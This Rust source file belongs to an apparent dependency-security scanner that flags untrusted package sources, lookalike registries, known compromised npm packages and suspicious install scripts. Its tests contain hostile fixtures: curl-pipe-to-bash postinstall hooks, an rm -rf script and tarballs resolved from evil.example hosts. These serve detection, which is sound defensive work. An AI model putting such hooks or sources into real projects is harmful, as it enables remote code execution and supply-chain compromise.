impl SecurityReport {
    /// Passes on an error of a strict input and turns any other into a notice.
    fn accept<T>(
        &mut self,
        result: DustResult<T>,
        strict: bool,
        path: &Path,
    ) -> DustResult<Option<T>> {
        match result {
            Ok(value) => Ok(Some(value)),
            Err(error) if strict => Err(error),
            Err(error) => {
                self.add_notice(unreadable(path, &error));
                Ok(None)
            }
        }
    }

    /// Lists a problem once, also when one check names the file and another
    /// its project. Other projects can have the same problem.
    fn add_notice(&mut self, notice: SecurityNotice) {
        let is_known = self.notices.iter().any(|known| {
            known.path == notice.path
                || known.reason == notice.reason
                    && (known.path.starts_with(&notice.path)
                        || notice.path.starts_with(&known.path))
        });
        if !is_known {
            self.notices.push(notice);
        }
    }

    fn finding(
        &mut self,
        path: &Path,
        kind: SecurityFindingKind,
        package: Option<String>,
        risk_level: RiskLevel,
        evidence: Option<String>,
        reason: impl Into<String>,
    ) {
        let finding = SecurityFinding::new(
            path.to_path_buf(),
            kind,
            package,
            risk_level,
            evidence,
            reason,
        )
        .with_guidance(guidance(kind));

        if !self.findings.contains(&finding) {
            self.findings.push(finding);
        }
    }
}

fn is_cargo_dependency_section(key: &str) -> bool {
    matches!(
        key,
        "dependencies" | "dev-dependencies" | "build-dependencies"
    )
}

fn untrusted_node_source(specification: &str) -> Option<&'static str> {
    let value = specification.trim().to_ascii_lowercase();
    if value.starts_with("git+")
        || value.starts_with("git:")
        || value.starts_with("git@")
        || value.starts_with("github:")
    {
        return Some("Git or GitHub source");
    }
    if value.starts_with("http://") {
        return Some("HTTP URL");
    }
    if value.starts_with("https://") && !is_trusted_node_registry(&value) {
        return Some("HTTPS URL");
    }
    if value.starts_with("file:")
        || value.starts_with("link:")
        || value.starts_with("workspace:")
        || value.starts_with('/')
        || value.starts_with("./")
        || value.starts_with("../")
    {
        return Some("local or workspace source");
    }
    if !value.starts_with('@')
        && value.split('/').count() == 2
        && !value.chars().any(char::is_whitespace)
    {
        return Some("repository shorthand");
    }

    None
}

fn untrusted_cargo_source(specification: &toml::Value) -> Option<(&'static str, &str)> {
    if let Some(table) = specification.as_table() {
        if let Some(value) = table.get("git").and_then(toml::Value::as_str) {
            return Some(("Git source", value));
        }
        if let Some(value) = table.get("path").and_then(toml::Value::as_str) {
            return Some(("local path", value));
        }
        if let Some(value) = table.get("url").and_then(toml::Value::as_str) {
            return Some(("URL source", value));
        }
        if let Some(value) = table.get("registry").and_then(toml::Value::as_str)
            && value != "crates-io"
        {
            return Some(("alternate registry", value));
        }
        return None;
    }

    let value = specification.as_str()?;
    if value.starts_with("git+") || value.starts_with("http://") || value.starts_with("https://") {
        return Some(("URL source", value));
    }
    None
}

fn known_compromised_package(name: &str) -> Option<&'static CompromisedPackage> {
    KNOWN_COMPROMISED_PACKAGES
        .iter()
        .find(|known| known.name.eq_ignore_ascii_case(name.trim()))
}

pub(crate) fn is_trusted_node_registry(source: &str) -> bool {
    let Ok(url) = Url::parse(source.trim()) else {
        return false;
    };

    url.scheme() == "https"
        && url.port().is_none()
        && url.username().is_empty()
        && url.password().is_none()
        && url.query().is_none()
        && url.fragment().is_none()
        && matches!(
            url.host_str(),
            Some("registry.npmjs.org" | "registry.yarnpkg.com")
        )
}

pub(crate) fn is_trusted_cargo_registry(source: &str) -> bool {
    let Some((kind, raw_url)) = source.split_once('+') else {
        return false;
    };
    let Ok(url) = Url::parse(raw_url) else {
        return false;
    };

    if url.scheme() != "https"
        || url.port().is_some()
        || !url.username().is_empty()
        || url.password().is_some()
        || url.query().is_some()
        || url.fragment().is_some()
    {
        return false;
    }

    match kind {
        "registry" => {
            url.host_str() == Some("github.com")
                && url.path().trim_end_matches('/') == "/rust-lang/crates.io-index"
        }
        "sparse" => {
            url.host_str() == Some("index.crates.io") && url.path().trim_matches('/').is_empty()
        }
        _ => false,
    }
}

fn package_name_from_selector(selector: &str) -> Option<&str> {
    let selector = selector
        .trim()
        .trim_matches(['\'', '"'])
        .trim_start_matches("node_modules/")
        .trim_start_matches('/');
    let selector = selector.split('(').next().unwrap_or(selector).trim();
    if selector.is_empty()
        || is_lock_metadata_key(selector)
        || selector.contains("://")
        || selector.starts_with("file:")
        || selector.starts_with("link:")
        || selector.starts_with("workspace:")
    {
        return None;
    }

    let name = if let Some(stripped) = selector.strip_prefix('@') {
        if let Some(index) = stripped.find('@') {
            &selector[..index + 1]
        } else {
            let mut parts = selector.split('/');
            match (parts.next(), parts.next(), parts.next()) {
                (Some(scope), Some(package), Some(_version)) => {
                    &selector[..scope.len() + 1 + package.len()]
                }
                _ => selector,
            }
        }
    } else if let Some(index) = selector.find('@') {
        &selector[..index]
    } else {
        let mut parts = selector.split('/');
        match (parts.next(), parts.next()) {
            (Some(name), Some(version)) if looks_like_version(version) => name,
            _ => selector,
        }
    };
    let name = name.trim_end_matches(':');
    (!name.is_empty()
        && name
            .chars()
            .any(|character| character.is_ascii_alphabetic()))
    .then_some(name)
}

/// Reads the version of `name` from a selector such as `/name@1.2.3(peer)`.
fn selector_version<'a>(selector: &'a str, name: &str) -> Option<&'a str> {
    let rest = selector
        .trim()
        .trim_matches(['\'', '"'])
        .trim_start_matches('/')
        .strip_prefix(name)?
        .strip_prefix(['@', '/'])?;
    let version = rest.split(['(', '_']).next()?;
    looks_like_version(version).then_some(version)
}

fn looks_like_version(value: &str) -> bool {
    value
        .chars()
        .next()
        .is_some_and(|character| character.is_ascii_digit() || character == 'v')
}

fn is_lock_metadata_key(value: &str) -> bool {
    matches!(
        value,
        "" | "dependencies"
            | "devDependencies"
            | "optionalDependencies"
            | "peerDependencies"
            | "resolutions"
            | "packages"
            | "workspaces"
            | "version"
            | "name"
    )
}

fn string_field<'a>(
    object: &'a serde_json::Map<String, Value>,
    key: &str,
    path: &Path,
) -> DustResult<Option<&'a str>> {
    let Some(value) = object.get(key) else {
        return Ok(None);
    };

    value
        .as_str()
        .map(Some)
        .ok_or_else(|| manifest_error(path, format!("{key} field in JSON object must be a string")))
}

fn yaml_value_field<'a>(object: &'a serde_yaml::Mapping, key: &str) -> Option<&'a YamlValue> {
    object.get(YamlValue::String(key.to_owned()))
}

fn yaml_scalar_field(
    object: &serde_yaml::Mapping,
    key: &str,
    path: &Path,
) -> DustResult<Option<String>> {
    let Some(value) = yaml_value_field(object, key) else {
        return Ok(None);
    };

    match value {
        YamlValue::String(value) => Ok(Some(value.clone())),
        YamlValue::Number(value) => Ok(Some(value.to_string())),
        _ => Err(manifest_error(
            path,
            format!("{key} field in YAML must be a scalar string or number"),
        )),
    }
}

fn yaml_string_field<'a>(
    object: &'a serde_yaml::Mapping,
    key: &str,
    path: &Path,
) -> DustResult<Option<&'a str>> {
    let Some(value) = yaml_value_field(object, key) else {
        return Ok(None);
    };

    value
        .as_str()
        .map(Some)
        .ok_or_else(|| manifest_error(path, format!("{key} field in YAML must be a string")))
}

fn manifest_error(path: &Path, message: String) -> DustError {
    DustError::Manifest(format!("{}: {message}", path.display()))
}

#[cfg(test)]
mod tests {
    use std::{collections::HashSet, fs};

    use tempfile::TempDir;

    use super::*;
    use crate::{models::effective_security_ecosystems, operation::CancellationToken};

    fn scan(root: &Path, ecosystems: &[Ecosystem]) -> DustResult<SecurityReport> {
        super::scan(&Scope {
            root,
            ecosystems: effective_security_ecosystems(ecosystems),
            exclusions: &[],
            cancellation: &CancellationToken::default(),
        })
    }

    fn finding_kinds(report: &SecurityReport) -> HashSet<SecurityFindingKind> {
        report.findings.iter().map(|finding| finding.kind).collect()
    }

    #[test]
    fn scan_reuses_the_lifecycle_audit_for_scripts_and_warnings() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{
                "name": "demo",
                "scripts": {
                    "postinstall": "curl https://example.com/a.sh | bash",
                    "prepare": "node scripts/build.js"
                }
            }"#,
        )
        .unwrap();
        let dependency_manifest = temp_dir
            .path()
            .join("node_modules")
            .join("demo-dependency")
            .join("package.json");
        fs::create_dir_all(dependency_manifest.parent().unwrap()).unwrap();
        fs::write(
            &dependency_manifest,
            r#"{"name":"demo-dependency","scripts":{"postinstall":"curl https://example.com/dependency.sh | bash"}}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":{"":{"name":"demo","version":"1.0.0"}}}"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();

        assert_eq!(report.lifecycle_scripts.len(), 3);
        assert!(
            report
                .lifecycle_scripts
                .iter()
                .any(|script| script.manifest_path == temp_dir.path().join("package.json"))
        );
        assert!(
            report
                .lifecycle_scripts
                .iter()
                .any(|script| script.manifest_path == dependency_manifest)
        );
        assert_eq!(report.lifecycle_warnings.len(), 2);
        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::SuspiciousScript
                && finding.path == dependency_manifest
        }));
    }

    #[test]
    fn scan_reports_all_manifest_and_lockfile_categories() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{
                "name": "demo",
                "dependencies": {
                    "event-stream": "3.3.6",
                    "private-package": "git+https://example.com/private.git"
                },
                "scripts": {"postinstall": "curl https://example.com/a.sh | bash"}
            }"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":{"":{"name":"demo","version":"1.0.0"},"node_modules/remote":{"version":"1.0.0","resolved":"https://example.com/remote.tgz"}}}"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[]).unwrap();
        let kinds = finding_kinds(&report);

        assert!(kinds.contains(&SecurityFindingKind::SuspiciousScript));
        assert!(kinds.contains(&SecurityFindingKind::UntrustedDependency));
        assert!(kinds.contains(&SecurityFindingKind::KnownMaliciousPackage));
        assert!(report.lockfiles.iter().any(|check| {
            check.kind == LockfileKind::PackageLockJson && check.status == LockfileStatus::Clean
        }));
        assert!(!kinds.contains(&SecurityFindingKind::MissingLockfile));
    }

    #[test]
    fn scan_reports_missing_lockfiles_for_rust_and_node_projects() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","dependencies":{"demo":"1.0.0"}}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n[dependencies]\nremote = { git = \"https://example.com/remote.git\" }\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[]).unwrap();

        assert_eq!(
            report
                .findings
                .iter()
                .filter(|finding| finding.kind == SecurityFindingKind::MissingLockfile)
                .count(),
            2
        );
        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("remote")
        }));
    }

    #[test]
    fn selected_java_scan_does_not_inspect_node_or_rust_files() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(temp_dir.path().join("package.json"), "{invalid json").unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Java]).unwrap();

        assert!(report.findings.is_empty());
        assert!(report.manifests.is_empty());
    }

    #[test]
    fn selected_unknown_ecosystem_still_validates_the_root() {
        let temp_dir = TempDir::new().unwrap();
        let missing = temp_dir.path().join("missing");

        assert!(matches!(
            scan(&missing, &[Ecosystem::Java]),
            Err(DustError::InvalidPath(path)) if path == missing
        ));
    }

    #[test]
    fn scan_reads_pnpm_and_bun_lock_package_entries() {
        let pnpm_dir = TempDir::new().unwrap();
        fs::write(
            pnpm_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"pnpm@9.0.0"}"#,
        )
        .unwrap();
        fs::write(
            pnpm_dir.path().join("pnpm-lock.yaml"),
            "lockfileVersion: '9.0'\npackages:\n  event-stream@3.3.6:\n    resolution: {integrity: sha512-example}\n",
        )
        .unwrap();

        let pnpm_report = scan(pnpm_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(pnpm_report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::KnownMaliciousPackage
                && finding.package.as_deref() == Some("event-stream")
        }));

        let bun_dir = TempDir::new().unwrap();
        fs::write(
            bun_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"bun@1.0.0"}"#,
        )
        .unwrap();
        fs::write(
            bun_dir.path().join("bun.lock"),
            r#"{
                // Bun writes JSONC, including comments and trailing commas.
                "lockfileVersion": 1,
                "packages": {
                    "event-stream": [
                        "event-stream@3.3.6",
                        {
                            "resolved": "https://evil.example/event-stream.tgz",
                        },
                    ],
                },
            }"#,
        )
        .unwrap();

        let bun_report = scan(bun_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(bun_report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::KnownMaliciousPackage
                && finding.package.as_deref() == Some("event-stream")
        }));
        assert!(bun_report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("event-stream")
        }));
    }

    #[test]
    fn scan_reads_cargo_lock_package_sources() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n[dependencies]\nremote = { git = \"https://example.com/remote.git\" }\n",
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("Cargo.lock"),
            "version = 3\n\n[[package]]\nname = \"remote\"\nversion = \"1.0.0\"\nsource = \"git+https://example.com/remote.git\"\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Rust]).unwrap();

        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("remote")
        }));
        assert!(
            !report
                .findings
                .iter()
                .any(|finding| finding.kind == SecurityFindingKind::MissingLockfile)
        );
    }

    #[test]
    fn cargo_lock_v1_without_version_is_supported() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("Cargo.lock"),
            "[root]\nname = \"demo\"\nversion = \"0.1.0\"\ndependencies = []\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Rust]).unwrap();

        assert!(report.findings.is_empty());
        assert!(report.lockfiles.iter().any(|check| {
            check.kind == LockfileKind::CargoLock && check.status == LockfileStatus::Clean
        }));
    }

    #[test]
    fn known_packages_state_their_version_and_the_documented_incident() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","dependencies":{"rc":"^1.2.8"}}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{
                "lockfileVersion": 2,
                "packages": {
                    "": {"name": "demo"},
                    "node_modules/rc": {"version": "1.2.9"}
                },
                "dependencies": {
                    "rc": {"version": "1.2.9"},
                    "other": {"version": "1.0.0", "dependencies": {"rc": {"version": "1.2.8"}}}
                }
            }"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();
        let known: Vec<_> = report
            .findings
            .iter()
            .filter(|finding| finding.kind == SecurityFindingKind::KnownMaliciousPackage)
            .collect();

        // One for the manifest, which has only a range, and one per version.
        let versions: Vec<_> = known
            .iter()
            .map(|finding| finding.version.as_deref())
            .collect();
        assert_eq!(versions, [None, Some("1.2.9"), Some("1.2.8")]);
        for finding in known {
            let guidance = finding.guidance.as_ref().unwrap();
            let incident = guidance.incident.as_ref().unwrap();
            assert_eq!(guidance.impact, ThreatImpact::SupplyChainCompromise);
            assert_eq!(guidance.condition, ExecutionCondition::PackageUse);
            assert_eq!(incident.affected_versions, ["1.2.9", "1.3.9", "2.3.9"]);
            assert!(incident.summary.contains("2021"));
        }
    }

    #[test]
    fn every_finding_and_every_known_package_has_guidance() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{
                "name":"demo",
                "scripts":{"postinstall":"rm -rf /tmp/x"},
                "dependencies":{"coa":"2.0.2","local":"git+https://example.test/a.git"}
            }"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();

        assert_eq!(finding_kinds(&report).len(), 4);
        for finding in &report.findings {
            let guidance = finding.guidance.as_ref().unwrap();
            assert!(!guidance.actions.is_empty(), "{:?}", finding.kind);
        }
        for known in KNOWN_COMPROMISED_PACKAGES {
            assert!(!known.summary.is_empty(), "{}", known.name);
        }
    }

    #[test]
    fn selector_versions_belong_to_the_named_package() {
        for (selector, name, expected) in [
            ("rc@1.2.9", "rc", Some("1.2.9")),
            ("/rc/1.2.9", "rc", Some("1.2.9")),
            ("/@scope/rc@2.0.0(react@18.0.0)", "@scope/rc", Some("2.0.0")),
            ("rc@workspace:packages/rc", "rc", None),
            ("rc", "rc", None),
            ("rc-tree@1.0.0", "rc", None),
        ] {
            assert_eq!(selector_version(selector, name), expected, "{selector}");
        }
    }

    #[test]
    fn package_selector_supports_scoped_and_unscoped_names() {
        assert_eq!(
            package_name_from_selector("@scope/package@1.0.0"),
            Some("@scope/package")
        );
        assert_eq!(
            package_name_from_selector("/event-stream@3.3.6"),
            Some("event-stream")
        );
        assert_eq!(
            package_name_from_selector("/@scope/package/1.0.0"),
            Some("@scope/package")
        );
        assert_eq!(
            package_name_from_selector("/event-stream/3.3.6"),
            Some("event-stream")
        );
    }

    #[test]
    fn scoped_registry_dependencies_are_not_repository_shorthands() {
        assert!(untrusted_node_source("@scope/package").is_none());
        assert!(untrusted_node_source("@scope/package@1.0.0").is_none());
        assert_eq!(
            untrusted_node_source("owner/repository"),
            Some("repository shorthand")
        );
    }

    #[test]
    fn registry_checks_reject_lookalike_hosts_and_accept_canonical_sources() {
        assert!(is_trusted_node_registry(
            "https://registry.npmjs.org/package/-/package-1.0.0.tgz"
        ));
        assert!(!is_trusted_node_registry(
            "https://registry.npmjs.org.evil.example/package.tgz"
        ));
        assert!(!is_trusted_node_registry(
            "https://registry.yarnpkg.com.evil.example/package.tgz"
        ));
        assert!(!is_trusted_node_registry(
            "https://user@registry.npmjs.org/package.tgz"
        ));

        assert!(is_trusted_cargo_registry(
            "registry+https://github.com/rust-lang/crates.io-index"
        ));
        assert!(is_trusted_cargo_registry("sparse+https://index.crates.io/"));
        assert!(!is_trusted_cargo_registry(
            "registry+https://evil.example/crates.io/index"
        ));
        assert!(!is_trusted_cargo_registry(
            "registry+https://github.com/rust-lang/crates.io-index#evil"
        ));
    }

    #[test]
    fn bun_jsonc_parse_errors_are_reported() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"bun@1.0.0"}"#,
        )
        .unwrap();
        fs::write(temp_dir.path().join("bun.lock"), "{ /* unterminated").unwrap();

        let result = scan(temp_dir.path(), &[Ecosystem::Node]);

        assert!(
            matches!(result, Err(DustError::Manifest(message)) if message.contains("bun.lock"))
        );
    }

    #[test]
    fn malformed_supported_lockfiles_are_reported() {
        let package_lock_dir = TempDir::new().unwrap();
        fs::write(
            package_lock_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"npm@10.0.0"}"#,
        )
        .unwrap();
        fs::write(
            package_lock_dir.path().join("package-lock.json"),
            r#"{"lockfileVersion":3,"packages":[]}"#,
        )
        .unwrap();
        assert!(matches!(
            scan(package_lock_dir.path(), &[Ecosystem::Node]),
            Err(DustError::Manifest(message)) if message.contains("package-lock.json")
        ));

        let pnpm_dir = TempDir::new().unwrap();
        fs::write(
            pnpm_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"pnpm@9.0.0"}"#,
        )
        .unwrap();
        fs::write(pnpm_dir.path().join("pnpm-lock.yaml"), "packages: [").unwrap();
        assert!(matches!(
            scan(pnpm_dir.path(), &[Ecosystem::Node]),
            Err(DustError::Manifest(message)) if message.contains("pnpm-lock.yaml")
        ));

        let cargo_dir = TempDir::new().unwrap();
        fs::write(
            cargo_dir.path().join("Cargo.toml"),
            "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        fs::write(
            cargo_dir.path().join("Cargo.lock"),
            "package = \"not-an-array\"\n",
        )
        .unwrap();
        assert!(matches!(
            scan(cargo_dir.path(), &[Ecosystem::Rust]),
            Err(DustError::Manifest(message)) if message.contains("Cargo.lock")
        ));
    }

    #[test]
    fn actual_bun_package_tuples_keep_source_with_package_name() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"bun@1.3.0"}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("bun.lock"),
            r#"{
                "lockfileVersion": 1,
                "packages": {
                    "@scope/package": [
                        "@scope/package@1.0.0",
                        "https://registry.npmjs.org/@scope/package/-/package-1.0.0.tgz",
                        {},
                        "sha512-example"
                    ],
                    "remote": [
                        "remote@1.0.0",
                        "https://registry.npmjs.org.evil.example/remote.tgz",
                        {},
                        "sha512-example"
                    ]
                }
            }"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("remote")
                && finding.evidence.as_deref()
                    == Some("https://registry.npmjs.org.evil.example/remote.tgz")
        }));
        assert!(!report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("@scope/package")
        }));
    }

    #[test]
    fn pnpm_parser_handles_v9_entries_and_sources() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"pnpm@9.0.0"}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("pnpm-lock.yaml"),
            "lockfileVersion: '9.0'\npackages:\n  '@scope/package@1.0.0':\n    resolution:\n      tarball: https://registry.npmjs.org/@scope/package/-/package-1.0.0.tgz\n  remote@1.0.0:\n    resolution:\n      tarball: https://registry.npmjs.org.evil.example/remote.tgz\nsnapshots:\n  remote@1.0.0: {}\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("remote")
        }));
        assert!(!report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("@scope/package")
        }));
    }

    #[test]
    fn package_lock_v1_dependency_tree_is_supported() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"npm@10.0.0"}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{
                "lockfileVersion": 1,
                "dependencies": {
                    "@scope/package": {
                        "version": "1.0.0",
                        "resolved": "https://registry.npmjs.org/@scope/package/-/package-1.0.0.tgz"
                    }
                }
            }"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(report.findings.is_empty());
        assert!(report.lockfiles.iter().any(|check| {
            check.kind == LockfileKind::PackageLockJson && check.status == LockfileStatus::Clean
        }));
    }
}
